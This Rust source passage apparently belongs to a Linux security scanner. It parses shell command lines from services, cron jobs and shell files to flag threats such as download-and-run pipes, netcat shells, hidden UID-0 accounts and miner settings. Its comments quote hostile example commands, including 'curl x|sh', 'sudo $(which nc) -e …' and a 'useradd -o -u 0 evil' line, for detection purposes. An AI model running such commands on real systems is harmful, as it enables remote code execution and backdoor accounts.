//! Shared helpers: assessing command lines (systemd, cron, rc.local, shell files), file
//! permissions, quoting, log times and a small base64 decoder.

use crate::clock;
use crate::config::Config;
pub use crate::display::{clip, clip_id};
use crate::finding::Severity;
pub use crate::verify::shq;
use jiff::civil::DateTime;
use jiff::SignedDuration;
use std::collections::{HashMap, HashSet};
use std::os::unix::fs::MetadataExt;

/// The finding for a folder that a user controls and whose search stopped at its limit.
pub fn cut_place_finding(module: &str, what: &str, limit: usize) -> crate::finding::Finding {
    let folder = what.split(" for ").next().unwrap_or(what).to_string();
    crate::finding::Finding::new(Severity::Medium, module, "SCAN-DIR-TOO-BIG", format!("A folder was not searched in full: {folder}"))
        .evidence(format!("The search of {what} stopped at its limit of {limit}; the rest of it was not looked at"))
        .about([folder.clone()])
        .description("A folder that a user controls holds more than any ordinary one. Someone may have filled it so that what is hidden among the files is never reached, or a program has made a mess. What is in the rest of the folder was not looked at.")
        .verify(crate::verify::Verify::cmd("ls -f").arg(&folder).pipe(crate::verify::Verify::cmd("wc -l")))
}

/// Record that a search stopped at its limit, so that an incomplete scan does not look clean.
pub fn cut_short(sys: &crate::sys::SysRoot, what: &str, limit: usize) {
    sys.note_cut_short(what, limit);
}

/// Like `take(limit)`, but records when there was more (in `sys`, the system that is scanned).
pub fn capped<I: Iterator>(sys: &crate::sys::SysRoot, items: I, limit: usize, what: impl Into<String>) -> Capped<I> {
    Capped { sys: sys.clone(), items, left: limit, limit, what: Some(what.into()) }
}

pub struct Capped<I> {
    sys: crate::sys::SysRoot,
    items: I,
    left: usize,
    limit: usize,
    what: Option<String>,
}

impl<I: Iterator> Iterator for Capped<I> {
    type Item = I::Item;

    fn next(&mut self) -> Option<I::Item> {
        // the module's time is up (see `deadline`)
        if crate::deadline::passed() {
            return None;
        }
        if self.left == 0 {
            // look one item further, once, to know whether anything was left out
            if let Some(what) = self.what.take() {
                if self.items.next().is_some() {
                    self.sys.note_cut_short(&what, self.limit);
                }
            }
            return None;
        }
        self.left -= 1;
        self.items.next()
    }
}

/// Is this a program of the Steam client in a home folder? Valve installs it there (also for
/// Debian's `steam-installer` package and the Flatpak), so no package owns it.
pub fn is_steam_path(exe: &str) -> bool {
    exe.starts_with("/home/")
        && ["/.local/share/Steam/", "/.steam/debian-installation/", "/.steam/steam/", "/.steam/root/"]
            .iter()
            .any(|d| exe.contains(d))
}

/// Ports the Steam client uses: games and Remote Play (27000-27100) and local discovery of other
/// Steam machines (4380).
pub fn is_steam_port(port: u16) -> bool {
    (27000..=27100).contains(&port) || port == 4380
}

/// The reason given for settings that only a cryptocurrency miner uses (also matched in shell histories).
pub const MINER_REASON: &str = "cryptocurrency miner settings";

/// A suspicious trait in a command.
#[derive(Debug, Clone, PartialEq)]
pub struct CmdIssue {
    pub severity: Severity,
    pub reason: String,
}

/// Every address in `text` with its credentials (`user:password@`) taken out. Only what stands
/// between `://` and the first `/`, `\`, `?` or `#` after it (or a space or a quote) names the
/// server, so an `@` further on, in a path or a query, is left alone: `http://evil.example/p.pac?x=@wpad.lan`
/// keeps showing `evil.example`. A browser reads `\` as `/` in a web address, so it ends the server
/// too (`http://evil.example\@wpad.lan`). Each address in the text is read on its own.
pub fn without_credentials(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(at) = rest.find("://") {
        let (head, tail) = rest.split_at(at + 3);
        out.push_str(head);
        let end = tail
            .find(|c: char| matches!(c, '/' | '\\' | '?' | '#' | '"' | '<' | '>') || c.is_whitespace())
            .unwrap_or(tail.len());
        let authority = &tail[..end];
        out.push_str(authority.rfind('@').map_or(authority, |a| &authority[a + 1..]));
        rest = &tail[end..];
    }
    out.push_str(rest);
    out
}

/// The highest severity in a list, if any.
pub fn max_severity(issues: &[CmdIssue]) -> Option<Severity> {
    issues.iter().map(|i| i.severity).max()
}

pub fn reasons(issues: &[CmdIssue]) -> String {
    issues.iter().map(|i| i.reason.as_str()).collect::<Vec<_>>().join("; ")
}

fn is_b64_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '='
}

const HOME_REASON: &str = "points to a home directory (/home)";

/// How a line of a shell script goes on in the next one.
#[derive(Clone, Copy, PartialEq)]
enum GoesOn {
    No,
    /// It ends in `\`, which the shell takes away with the line end: a word may go on.
    InTheWord,
    /// It ends in `|`, `||`, `&&` or `|&`: its command follows, after blank lines and comments too.
    WithACommand,
}

/// The lines of a shell script as the shell reads them: a line that ends in `\` goes on in the
/// next one (without a blank, unless one stands on either side: `cu\` and `rl` are `curl`), and so
/// does a line whose command is not finished (see [`GoesOn`]), also when a comment stands after it.
pub(crate) fn joined_lines(lines: &[&str]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let (mut goes_on, mut quote) = (GoesOn::No, None::<u8>);
    for raw in lines {
        let raw = raw.trim_end_matches('\r');
        let line = raw.trim();
        if goes_on == GoesOn::WithACommand && (line.is_empty() || line.starts_with('#') && quote.is_none()) {
            continue;
        }
        let start = match goes_on {
            GoesOn::No => {
                quote = None;
                out.push(String::new());
                0
            }
            GoesOn::WithACommand => {
                out.last_mut().expect("an open line").push(' ');
                0
            }
            GoesOn::InTheWord => {
                let last = out.last_mut().expect("an open line");
                let end = last.trim_end().len();
                if end < last.len() || raw.starts_with(char::is_whitespace) {
                    last.truncate(end);
                    last.push(' ');
                }
                usize::from(!last.ends_with(' ') && !last.is_empty())
            }
        };
        let last = out.last_mut().expect("a line");
        // (`start`: the line goes on inside a word, where a `#` is no comment)
        let comment = comment_start(line, start == 0, &mut quote);
        let code = comment.map_or(line, |at| line[..at].trim_end());
        // an even number of backslashes stands for themselves
        let backslashes = raw.len() - raw.trim_end_matches('\\').len();
        goes_on = if comment.is_none() && backslashes % 2 == 1 {
            last.push_str(&raw.trim_start()[..raw.trim_start().len() - 1]);
            GoesOn::InTheWord
        } else if code.ends_with('|') || code.ends_with("&&") || code.ends_with("|&") {
            last.push_str(code);
            GoesOn::WithACommand
        } else {
            last.push_str(line);
            GoesOn::No
        };
    }
    for line in &mut out {
        line.truncate(line.trim_end().len());
    }
    out
}

/// Where the comment of a line begins: a `#` that starts a word outside quotes. `quote` is the quote
/// the text before the line left open, and what this one leaves open.
fn comment_start(line: &str, mut word_starts: bool, quote: &mut Option<u8>) -> Option<usize> {
    let bytes = line.as_bytes();
    let mut at = 0;
    while at < bytes.len() {
        let b = bytes[at];
        match *quote {
            Some(open) => {
                if b == b'\\' && open == b'"' {
                    at += 1;
                } else if b == open {
                    *quote = None;
                }
                word_starts = false;
            }
            None => {
                match b {
                    b'#' if word_starts => return Some(at),
                    b'\\' => at += 1,
                    b'\'' | b'"' => *quote = Some(b),
                    _ => {}
                }
                word_starts = b.is_ascii_whitespace() || b";&|(".contains(&b);
            }
        }
        at += 1;
    }
    None
}

/// The words of a command that name a program to run: the first word of every command, and what a
/// shell, interpreter or wrapper is given.
pub fn program_words(cmd: &str) -> Vec<String> {
    started_words(cmd).into_iter().map(|(word, _)| word).collect()
}

/// [`program_words`], each with the shell or interpreter that is given it, without its version: a
/// script after `python3` is read by Python whatever it is called (`.` and `source` are the shell's).
pub(super) fn started_words(cmd: &str) -> Vec<(String, Option<String>)> {
    const STARTERS: [&str; 6] = ["env", "nohup", "setsid", "exec", "nice", "ionice"];
    const WRAPPERS: [&str; 20] = [
        "sh", "bash", "dash", "zsh", "env", "nohup", "setsid", "exec", "nice", "ionice", "python", "python3", "perl",
        "source", ".", "php", "ruby", "node", "nodejs", "lua",
    ];
    // a wrapper with a version in its name: `python3.13`, `php8.4`, `lua5.4`
    let wraps = |word: &str| {
        let name = crate::procinfo::basename(word);
        WRAPPERS.contains(&name) || WRAPPERS.contains(&name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.'))
    };
    let mut out = Vec::new();
    // each command of the line, also in parentheses and substitutions (`(sh /run/user/x)`)
    for segment in segments(cmd) {
        let (mut expect, mut by) = (true, None::<String>);
        let mut words = segment.words.into_iter();
        while let Some(word) = words.next() {
            // `java -jar /opt/x.jar`: the archive is what runs; a class path is not
            if expect && crate::procinfo::basename(&word) == "java" {
                out.push((word, None));
                out.extend(words.by_ref().skip_while(|w| w != "-jar").nth(1).map(|jar| (jar, None)));
                expect = false;
                continue;
            }
            // options and NAME=value settings come between a wrapper and its program
            if !expect || word.starts_with('-') || (word.contains('=') && !word.starts_with('/')) {
                continue;
            }
            // sh -c "program arguments"
            if word.contains(char::is_whitespace) && !word.starts_with('/') {
                out.extend(started_words(&word));
                expect = false;
                continue;
            }
            expect = wraps(&word);
            let name = crate::procinfo::basename(&word);
            let interpreter = (expect && !STARTERS.contains(&name)).then(|| name.to_string());
            out.push((word, std::mem::replace(&mut by, interpreter)));
        }
    }
    out
}

/// Is a program in a home folder kept in a place where programs do not belong?
pub fn risky_home_place(path: &str, cfg: &Config) -> Option<&'static str> {
    let rest = match path.strip_prefix("/home/") {
        Some(r) => r.split_once('/')?.1,
        None => path.strip_prefix("/root/")?,
    };
    if cfg.download_dirs.iter().any(|d| rest.starts_with(&format!("{d}/"))) {
        Some("the download folder")
    } else if rest.starts_with(".local/share/Trash/") {
        Some("the wastebasket")
    } else if rest.starts_with(".cache/") {
        Some("a cache folder")
    } else if crate::procinfo::basename(rest).starts_with('.') {
        Some("a hidden file")
    } else {
        None
    }
}

/// Like [`analyze_command`], for what a user starts from their own files (autostart, user services,
/// own cron jobs, shell files): pointing into a home folder is normal there, but running something
/// from the download folder, a cache or a hidden file is not.
pub fn analyze_user_command(cmd: &str, cfg: &Config) -> Vec<CmdIssue> {
    let mut out = analyze_command(cmd, cfg);
    out.retain(|i| i.reason != HOME_REASON);
    for word in program_words(cmd) {
        let path = ["%h/", "~/", "$HOME/", "${HOME}/"]
            .iter()
            .find_map(|p| word.strip_prefix(p))
            .map(|rest| format!("/home/user/{rest}"))
            .unwrap_or(word);
        if let Some(place) = risky_home_place(&path, cfg) {
            let reason = format!("runs a program from {place}");
            if !out.iter().any(|i| i.reason == reason) {
                out.push(CmdIssue { severity: Severity::Medium, reason });
            }
        }
    }
    out
}

/// Is this a program inside a mounted AppImage (its own file system under /tmp)?
pub fn is_appimage_mount(sys: &crate::sys::SysRoot, exe: &str) -> bool {
    exe.starts_with("/tmp/.mount_")
        && crate::mounttable::read(sys).iter().any(|m| {
            m.kind.starts_with("fuse")
                && m.point.starts_with("/tmp/.mount_")
                && exe.starts_with(&format!("{}/", m.point))
        })
}

/// The commands of a line, as lists of words: split at `;`, `&&`, `||`, `&` and `|` (a pipe) outside
/// quotes, also where no space is written (`curl x|sh`). `piped` says that the command reads what the
/// one before it writes.
struct Segment {
    words: Vec<String>,
    piped: bool,
}

fn segments(line: &str) -> Vec<Segment> {
    shell_words(line, true)
}

/// What stands for a command substitution in the word of the command around it: an unknown value,
/// read as a bare variable is (`python3 $(true) -c …` still has its code option).
const SUBSTITUTED: &str = "$_";

/// A substitution or a parenthesis open in [`shell_words`].
enum Open {
    /// `$(…)`, a backquote, `<(…)` or `>(…)`: the command around it waits with its words, the word
    /// it was in, whether it was piped and whether a double quote goes on after it.
    Substitution { closer: char, words: Vec<String>, cur: String, piped: bool, in_double: bool, first: usize },
    /// `(…)`: a command of its own, as written.
    Group,
}

/// The program a substitution names when it only looks one up: `$(which nc)`, `$(command -v nc)`.
fn looked_up(words: &[String]) -> Option<&str> {
    match words {
        [which, name] if which == "which" => Some(name),
        [command, v, name] if command == "command" && (v == "-v" || v == "-V") => Some(name),
        [ty, p, name] if ty == "type" && p == "-P" => Some(name),
        _ => None,
    }
}

/// Does nothing follow a substitution in its word: a blank, an operator, the end, or the double
/// quote it stood in?
fn ends_a_word(next: Option<&char>, in_double: bool) -> bool {
    match next {
        None => true,
        Some('"') => in_double,
        Some(&next) => next.is_whitespace() || matches!(next, ';' | '|' | '&' | ')'),
    }
}

/// Is an `&` part of a redirection, not an operator: right after `<` or `>` (`2>&1`, `<&0`) or right
/// before `>` (`&>file`)? `curl x | sh 2>&1` is two commands, not `sh 2>` and `1`.
fn in_redirection(cur: &str, next: Option<&char>) -> bool {
    cur.ends_with(['<', '>']) || next == Some(&'>')
}

/// The one reader of words for [`segments`] and [`split_quoted`]: a quote (`"` or `'`) holds spaces
/// and is taken away. Without `operators`, nothing else is special (no backslash, no substitution)
/// and all the line's words are one command. With `operators`, the line is also split into commands
/// at `;`, `&&`, `||`, `&` and `|`, and a parenthesis outside quotes is a command of its own. A
/// command substitution (`$(…)`, backquotes, also in double quotes, and `<(…)`, `>(…)`) is read as a
/// command of its own, and the command around it goes on after it with an unknown word where it
/// stood (`a$(x)b` is one word), so that `useradd -p $(openssl passwd x) -o -u 0 evil` keeps its
/// options; a word that is only `$(which nc)` stands for `nc` wherever it is. A backslash outside quotes keeps the
/// next character as it is (`py\thon3` is `python3`), and a run of `!` before a command's first word
/// is left out. (`substitution::commands` reads a line as the shell does, and `redact::split` keeps
/// the quotes and where each word stands: they answer other questions, and read some lines
/// differently on purpose.)
fn shell_words(line: &str, operators: bool) -> Vec<Segment> {
    let mut out = Vec::new();
    let mut words: Vec<String> = Vec::new();
    let mut cur = String::new();
    let mut quote: Option<char> = None;
    let mut piped_next = false;
    let mut open: Vec<Open> = Vec::new();
    let mut chars = line.chars().peekable();
    let end_word = |words: &mut Vec<String>, cur: &mut String| {
        if !cur.is_empty() {
            words.push(std::mem::take(cur));
        }
    };
    let end_command = |out: &mut Vec<Segment>, words: &mut Vec<String>, cur: &mut String, piped: bool| {
        end_word(words, cur);
        if let Some(first) = words.first_mut() {
            let bare = first.trim_start_matches('!');
            if !bare.is_empty() && bare.len() != first.len() {
                *first = bare.to_string();
            }
            out.push(Segment { words: std::mem::take(words), piped });
        }
    };
    // a substitution opens: the command around it waits
    let begin = |open: &mut Vec<Open>,
                 out: &Vec<Segment>,
                 words: &mut Vec<String>,
                 cur: &mut String,
                 piped: &mut bool,
                 closer: char,
                 in_double: bool| {
        open.push(Open::Substitution {
            closer,
            words: std::mem::take(words),
            cur: std::mem::take(cur),
            piped: std::mem::take(piped),
            in_double,
            first: out.len(),
        });
    };
    // a substitution closes: its command ends, and the one around it goes on with a word for it
    let finish = |open: Open,
                  out: &mut Vec<Segment>,
                  words: &mut Vec<String>,
                  cur: &mut String,
                  piped: &mut bool,
                  quote: &mut Option<char>,
                  alone: bool| {
        let Open::Substitution { words: outer, cur: outer_cur, piped: outer_piped, in_double, first, .. } = open else {
            return;
        };
        end_command(out, words, cur, *piped);
        let found = (out.len() == first + 1).then(|| looked_up(&out[first].words)).flatten();
        let stands = match found {
            // a word that is only `$(which X)` is X wherever it stands (`sudo $(which nc) -e …`)
            Some(name) if alone && outer_cur.is_empty() => name.to_string(),
            // an empty substitution (``) gives nothing: ``usermod is usermod
            _ if out.len() == first => String::new(),
            _ => SUBSTITUTED.to_string(),
        };
        *words = outer;
        *cur = outer_cur;
        cur.push_str(&stands);
        *piped = outer_piped;
        if in_double {
            *quote = Some('"');
        }
    };
    while let Some(c) = chars.next() {
        match quote {
            Some('"') if operators && (c == '`' || c == '$' && chars.peek() == Some(&'(')) => {
                if c == '$' {
                    chars.next();
                }
                begin(&mut open, &out, &mut words, &mut cur, &mut piped_next, if c == '`' { '`' } else { ')' }, true);
                quote = None;
            }
            Some(q) if c == q => quote = None,
            Some(_) => cur.push(c),
            None if c == '"' || c == '\'' => quote = Some(c),
            None if operators && c == '\\' => {
                if let Some(next) = chars.next().filter(|n| *n != '\n') {
                    cur.push(next);
                }
            }
            None if c.is_whitespace() => end_word(&mut words, &mut cur),
            None if operators && c == '&' && in_redirection(&cur, chars.peek()) => cur.push(c),
            None if operators && (c == '|' || c == ';' || c == '&') => {
                end_word(&mut words, &mut cur);
                // `||`, `&&` and `|&` are one operator
                let pipe = c == '|' && chars.peek() != Some(&'|');
                if matches!(chars.peek(), Some('|' | '&')) && c != ';' {
                    chars.next();
                }
                if !words.is_empty() {
                    end_command(&mut out, &mut words, &mut cur, piped_next);
                }
                piped_next = pipe;
            }
            None if operators && matches!(open.last(), Some(Open::Substitution { closer, .. }) if *closer == c) => {
                if let Some(top) = open.pop() {
                    let alone = ends_a_word(chars.peek(), matches!(top, Open::Substitution { in_double: true, .. }));
                    finish(top, &mut out, &mut words, &mut cur, &mut piped_next, &mut quote, alone);
                }
            }
            None if operators && (c == '`' || matches!(c, '$' | '<' | '>') && chars.peek() == Some(&'(')) => {
                if c != '`' {
                    chars.next();
                }
                begin(&mut open, &out, &mut words, &mut cur, &mut piped_next, if c == '`' { '`' } else { ')' }, false);
            }
            None if operators && (c == '(' || c == ')') => {
                end_command(&mut out, &mut words, &mut cur, piped_next);
                piped_next = false;
                if c == '(' {
                    open.push(Open::Group);
                } else if matches!(open.last(), Some(Open::Group)) {
                    open.pop();
                }
            }
            None => cur.push(c),
        }
    }
    // what is still open closes at the end of the line
    while let Some(top) = open.pop() {
        finish(top, &mut out, &mut words, &mut cur, &mut piped_next, &mut quote, true);
    }
    end_command(&mut out, &mut words, &mut cur, piped_next);
    out
}

/// The commands of a line and, inside them, the commands of every quoted word that holds more than
/// one (`sh -c 'curl x | sh'`, a unit's `Exec=` line), to a few levels deep.
fn all_segments(line: &str) -> Vec<Segment> {
    fn collect(line: &str, depth: usize, out: &mut Vec<Segment>) {
        for segment in segments(line) {
            if depth < 3 {
                for word in segment.words.iter().filter(|w| w.contains(char::is_whitespace) || w.contains('|')) {
                    collect(word, depth + 1, out);
                }
            }
            out.push(segment_clone(&segment));
        }
    }
    let mut out = Vec::new();
    collect(line, 0, &mut out);
    out
}

fn segment_clone(s: &Segment) -> Segment {
    Segment { words: s.words.clone(), piped: s.piped }
}

/// Every command of a line, those in quoted words and substitutions too (`sh -c "exec agetty …"`):
/// the program's name past what only starts it (`exec`, `env`, `sudo` …) and its arguments.
pub(crate) fn programs_and_arguments(line: &str) -> Vec<(String, Vec<String>)> {
    all_segments(line)
        .iter()
        .filter_map(|s| program_and_arguments(&s.words).map(|(name, args)| (name.to_string(), args.to_vec())))
        .collect()
}

/// Does a line start a shell that reads its commands from its input: `/bin/sh -i`, not `sh -c ls`
/// nor `sh /opt/x.sh`?
pub(super) fn starts_bare_shell(line: &str) -> bool {
    const SHELLS: [&str; 11] = ["sh", "bash", "dash", "zsh", "ash", "ksh", "mksh", "fish", "csh", "tcsh", "busybox"];
    programs_and_arguments(line)
        .iter()
        .any(|(program, args)| SHELLS.contains(&program.as_str()) && reads_code_from_stdin(program, args))
}

/// The program of the last command of a line (`cd /x && python3` gives `python3`), past what only
/// starts it.
pub(crate) fn last_program(line: &str) -> Option<String> {
    segments(line).iter().rev().find_map(|s| program_and_arguments(&s.words).map(|(name, _)| name.to_string()))
}

/// A program that only starts another: its short options that take a value in the next word (or
/// the rest of theirs), its long ones that do, and how many words of its own come before the
/// program it starts (`timeout 10`, `chroot /srv`, `flock /run/x.lock`, `taskset 0x3`, `chrt 5`).
struct Wrapper {
    name: &'static str,
    short: &'static str,
    long: &'static [&'static str],
    words: usize,
}

/// The programs that only start another (`sudo -n usermod …` runs usermod), from their manuals.
const WRAPPERS: &[Wrapper] = &[
    Wrapper {
        name: "sudo",
        short: "CDghpRrtTUu",
        long: &[
            "chdir",
            "chroot",
            "close-from",
            "group",
            "host",
            "prompt",
            "role",
            "type",
            "command-timeout",
            "other-user",
            "user",
        ],
        words: 0,
    },
    Wrapper { name: "doas", short: "aCu", long: &[], words: 0 },
    Wrapper { name: "env", short: "uCS", long: &["unset", "chdir", "split-string", "argv0"], words: 0 },
    Wrapper { name: "nice", short: "n", long: &["adjustment"], words: 0 },
    Wrapper { name: "ionice", short: "cnpPu", long: &["class", "classdata", "pid", "pgid", "uid"], words: 0 },
    Wrapper { name: "exec", short: "a", long: &[], words: 0 },
    Wrapper { name: "command", short: "", long: &[], words: 0 },
    Wrapper { name: "builtin", short: "", long: &[], words: 0 },
    Wrapper { name: "nohup", short: "", long: &[], words: 0 },
    Wrapper { name: "setsid", short: "", long: &[], words: 0 },
    Wrapper { name: "stdbuf", short: "ioe", long: &["input", "output", "error"], words: 0 },
    Wrapper { name: "timeout", short: "sk", long: &["signal", "kill-after"], words: 1 },
    Wrapper { name: "pkexec", short: "", long: &["user"], words: 0 },
    Wrapper {
        name: "run0",
        short: "ugD",
        long: &[
            "user",
            "group",
            "chdir",
            "setenv",
            "property",
            "unit",
            "nice",
            "description",
            "slice",
            "machine",
            "background",
            "shell-prompt-prefix",
        ],
        words: 0,
    },
    Wrapper {
        name: "systemd-run",
        short: "uMpEH",
        long: &[
            "unit",
            "property",
            "setenv",
            "host",
            "machine",
            "slice",
            "description",
            "working-directory",
            "uid",
            "gid",
            "nice",
            "on-active",
            "on-boot",
            "on-startup",
            "on-unit-active",
            "on-unit-inactive",
            "on-calendar",
            "on-clock-change",
            "on-timezone-change",
            "timer-property",
            "path-property",
            "socket-property",
            "service-type",
            "background",
            "shell-prompt-prefix",
            "expand-environment",
        ],
        words: 0,
    },
    Wrapper {
        name: "runuser",
        short: "ugGw",
        long: &["user", "group", "supp-group", "whitelist-environment"],
        words: 0,
    },
    Wrapper { name: "time", short: "fo", long: &["format", "output"], words: 0 },
    Wrapper { name: "chrt", short: "TPD", long: &["sched-runtime", "sched-period", "sched-deadline"], words: 1 },
    Wrapper { name: "taskset", short: "", long: &[], words: 1 },
    Wrapper {
        name: "unshare",
        short: "SGRw",
        long: &[
            "setuid",
            "setgid",
            "root",
            "wd",
            "map-user",
            "map-group",
            "map-users",
            "map-groups",
            "propagation",
            "setgroups",
            "monotonic",
            "boottime",
        ],
        words: 0,
    },
    Wrapper { name: "nsenter", short: "tSG", long: &["target", "setuid", "setgid"], words: 0 },
    Wrapper { name: "flock", short: "wEc", long: &["timeout", "conflict-exit-code", "command"], words: 1 },
    Wrapper {
        name: "xargs",
        short: "aEdIiLlnPs",
        long: &[
            "arg-file",
            "delimiter",
            "eof",
            "replace",
            "max-lines",
            "max-args",
            "max-procs",
            "max-chars",
            "process-slot-var",
        ],
        words: 0,
    },
    Wrapper { name: "chroot", short: "", long: &["userspec", "groups"], words: 1 },
    Wrapper {
        name: "setpriv",
        short: "",
        long: &[
            "reuid",
            "regid",
            "ruid",
            "rgid",
            "euid",
            "egid",
            "groups",
            "inh-caps",
            "ambient-caps",
            "bounding-set",
            "securebits",
            "pdeathsig",
            "selinux-label",
            "apparmor-profile",
            "landlock-access",
            "landlock-rule",
            "seccomp-filter",
        ],
        words: 0,
    },
];

/// Words that only lead into a command: the shell's keywords and `!` (`time` is a wrapper).
const LEADING_KEYWORDS: [&str; 9] = ["if", "then", "else", "elif", "do", "while", "until", "{", "!"];

/// The words a wrapper's options take, from `at` (past the wrapper's name): where the next word that
/// is no option of it stands.
fn past_wrapper_options(wrapper: &Wrapper, words: &[String], mut at: usize) -> usize {
    while at < words.len() {
        let w = words[at].as_str();
        if w == "--" {
            return at + 1;
        }
        // a redirection between a wrapper and its program (`sudo 2>/dev/null bash`)
        if let Some(file_follows) = redirection(w) {
            at += 1 + usize::from(file_follows);
            continue;
        }
        if let Some(long) = w.strip_prefix("--") {
            let takes = !long.contains('=') && wrapper.long.contains(&long);
            at += 1 + usize::from(takes);
            continue;
        }
        if let Some(cluster) = w.strip_prefix('-').filter(|c| !c.is_empty()) {
            // short options written together (`-nu root`); a valued one takes the rest or the next
            at += 1;
            for (k, c) in cluster.char_indices() {
                if wrapper.short.contains(c) {
                    at += usize::from(k + c.len_utf8() == cluster.len());
                    break;
                }
            }
            continue;
        }
        // NAME=value settings (`env LANG=C …`, `sudo LANG=C …`)
        if w.split_once('=').is_some_and(|(name, _)| is_variable_name(name)) {
            at += 1;
            continue;
        }
        break;
    }
    at
}

/// Is this a shell variable's name?
fn is_variable_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with(|c: char| c.is_ascii_digit())
        && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// What a line does with what it downloads: runs it at once, pipes something into a shell, runs
/// the file it saved, or only downloads.
fn download_issue(cmd: &str, downloads: bool, pipes_to_shell: bool) -> Option<(Severity, String)> {
    if downloads && pipes_to_shell || super::substitution::runs_downloaded(cmd) {
        Some((Severity::Critical, "downloads and runs code directly (curl/wget | sh)".into()))
    } else if pipes_to_shell {
        Some((Severity::High, "pipes data straight into a shell".into()))
    } else if downloads {
        super::substitution::runs_saved_download(cmd)
            .or_else(|| Some((Severity::Medium, "downloads files (curl/wget)".into())))
    } else {
        None
    }
}

/// See [`super::substitution::runs_saved_download`].
pub(crate) fn runs_saved_download(text: &str) -> Option<(Severity, String)> {
    super::substitution::runs_saved_download(text)
}

/// The value a word gives to a short option (`-u anna`, `-uanna`, `-nu anna`) or a long one
/// (`--user=anna`, `--user anna`), when it is `short` or `long` and the word after is `next`.
fn option_value(word: &str, next: Option<&String>, short: char, valued: &str, long: &str) -> Option<String> {
    if let Some(name) = word.strip_prefix("--") {
        return match name.split_once('=') {
            Some((name, value)) => (name == long).then(|| value.to_string()),
            None => next.filter(|_| name == long).cloned(),
        };
    }
    let cluster = word.strip_prefix('-')?;
    // the first option of the cluster that takes a value takes the rest of it
    let (at, option) = cluster.char_indices().find(|(_, c)| valued.contains(*c) || *c == short)?;
    let rest = &cluster[at + option.len_utf8()..];
    (option == short).then(|| if rest.is_empty() { next.cloned() } else { Some(rest.to_string()) }).flatten()
}

/// The user that `su` or `runuser` (without `-u`) is given: its first word that is no option.
fn su_user(words: &[String]) -> String {
    let mut words = words.iter();
    while let Some(word) = words.next() {
        let long = ["--command", "--session-command", "--shell", "--group", "--supp-group", "--whitelist-environment"];
        if long.contains(&word.as_str()) || word.len() > 1 && !word.starts_with("--") && word.starts_with('-') {
            // `-c`, `-s`, `-g`, `-G`, `-w` at the end of a cluster take the next word (`-lc x`)
            if word.starts_with("--") || word.ends_with(['c', 's', 'g', 'G', 'w']) {
                words.next();
            }
            continue;
        }
        if word != "-" && !word.starts_with("--") {
            return word.clone();
        }
    }
    "root".to_string()
}

/// The user that a command is run as, when it changes user first: `sudo -u`, `runuser -u`, `su … -c`
/// and `setpriv --reuid`, past what else only starts it.
fn changed_user(words: &[String]) -> Option<String> {
    let mut i = 0;
    while i < words.len() {
        let word = words[i].as_str();
        if LEADING_KEYWORDS.contains(&word) || word.split_once('=').is_some_and(|(name, _)| is_variable_name(name)) {
            i += 1;
            continue;
        }
        let (name, rest) = (crate::procinfo::basename(word), &words[i + 1..]);
        let wrapper = WRAPPERS.iter().find(|w| w.name == name);
        let end = wrapper.map_or(words.len(), |w| past_wrapper_options(w, words, i + 1)).min(words.len());
        let option = |short, valued, long| {
            (i + 1..end).find_map(|at| option_value(&words[at], words.get(at + 1), short, valued, long))
        };
        match name {
            "sudo" => return Some(option('u', "CDghpRrtTU", "user").unwrap_or_else(|| "root".to_string())),
            "runuser" => return Some(option('u', "cgGsw", "user").unwrap_or_else(|| su_user(rest))),
            "su" => return Some(su_user(rest)),
            "setpriv" => {
                if let Some(user) = option('\0', "", "reuid").or_else(|| option('\0', "", "euid")) {
                    return Some(user);
                }
            }
            _ => {}
        }
        i = end + wrapper?.words;
    }
    None
}

/// The words of a line's commands that run as another user than the line itself: word -> user. A
/// word that also stands in a command without such a change is not among them.
pub(super) fn words_of_other_users(line: &str) -> HashMap<String, String> {
    fn collect(line: &str, user: Option<&str>, depth: usize, all: &mut (HashMap<String, String>, HashSet<String>)) {
        for segment in segments(line) {
            let changed = changed_user(&segment.words);
            let user = changed.as_deref().or(user);
            for word in segment.words {
                if depth < 3 && word.contains(char::is_whitespace) {
                    collect(&word, user, depth + 1, all);
                }
                match user {
                    Some(user) => drop(all.0.entry(word).or_insert_with(|| user.to_string())),
                    None => drop(all.1.insert(word)),
                }
            }
        }
    }
    let changes = ["sudo", "runuser", "setpriv", "su "].iter().any(|name| line.contains(name));
    let mut all = (HashMap::new(), HashSet::new());
    if changes {
        collect(line, None, 0, &mut all);
    }
    let (mut changed, same) = all;
    changed.retain(|word, _| !same.contains(word));
    changed
}

/// The program of a command and its arguments, past what only starts it: the shell's keywords
/// (`if`, `then`, `do`, `{`, `!` …), `NAME=value` settings, and the programs of [`WRAPPERS`] with
/// their options (each its own: `sudo -n` takes no value, `nice -n 10` does) and their own words.
pub(crate) fn program_and_arguments(words: &[String]) -> Option<(&str, &[String])> {
    let mut i = 0;
    while i < words.len() {
        let word = words[i].as_str();
        if LEADING_KEYWORDS.contains(&word) || word.split_once('=').is_some_and(|(name, _)| is_variable_name(name)) {
            i += 1;
            continue;
        }
        // a redirection may stand before the program (`2>/dev/null curl …`); it is no program
        if let Some(file_follows) = redirection(word) {
            i += 1 + usize::from(file_follows);
            continue;
        }
        // `function f { … }` defines f, as `f() { … }` does: the body is the command
        if word == "function" && i + 1 < words.len() {
            i += 2;
            continue;
        }
        let name = crate::procinfo::basename(word);
        if let Some(wrapper) = WRAPPERS.iter().find(|w| w.name == name) {
            i = past_wrapper_options(wrapper, words, i + 1) + wrapper.words;
            continue;
        }
        return Some((name, &words[i + 1..]));
    }
    None
}

/// Does this program read the code it runs from its standard input? A shell or an interpreter with no
/// script, module or code on its command line: `sh`, `bash -s`, `python3 -`, `perl`. With a script
/// file (`python3 tool.py`), a module (`python3 -m json.tool`) or code (`perl -pe '...'`) what comes
/// in the pipe is data for it, not code.
pub(super) fn reads_code_from_stdin(program: &str, args: &[String]) -> bool {
    // `busybox sh` and `toybox sh`: the first word is the program busybox plays
    if matches!(program, "busybox" | "toybox") {
        return match args.split_first() {
            Some((applet, rest)) if !applet.starts_with('-') => reads_code_from_stdin(applet, rest),
            _ => false,
        };
    }
    let base = program.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
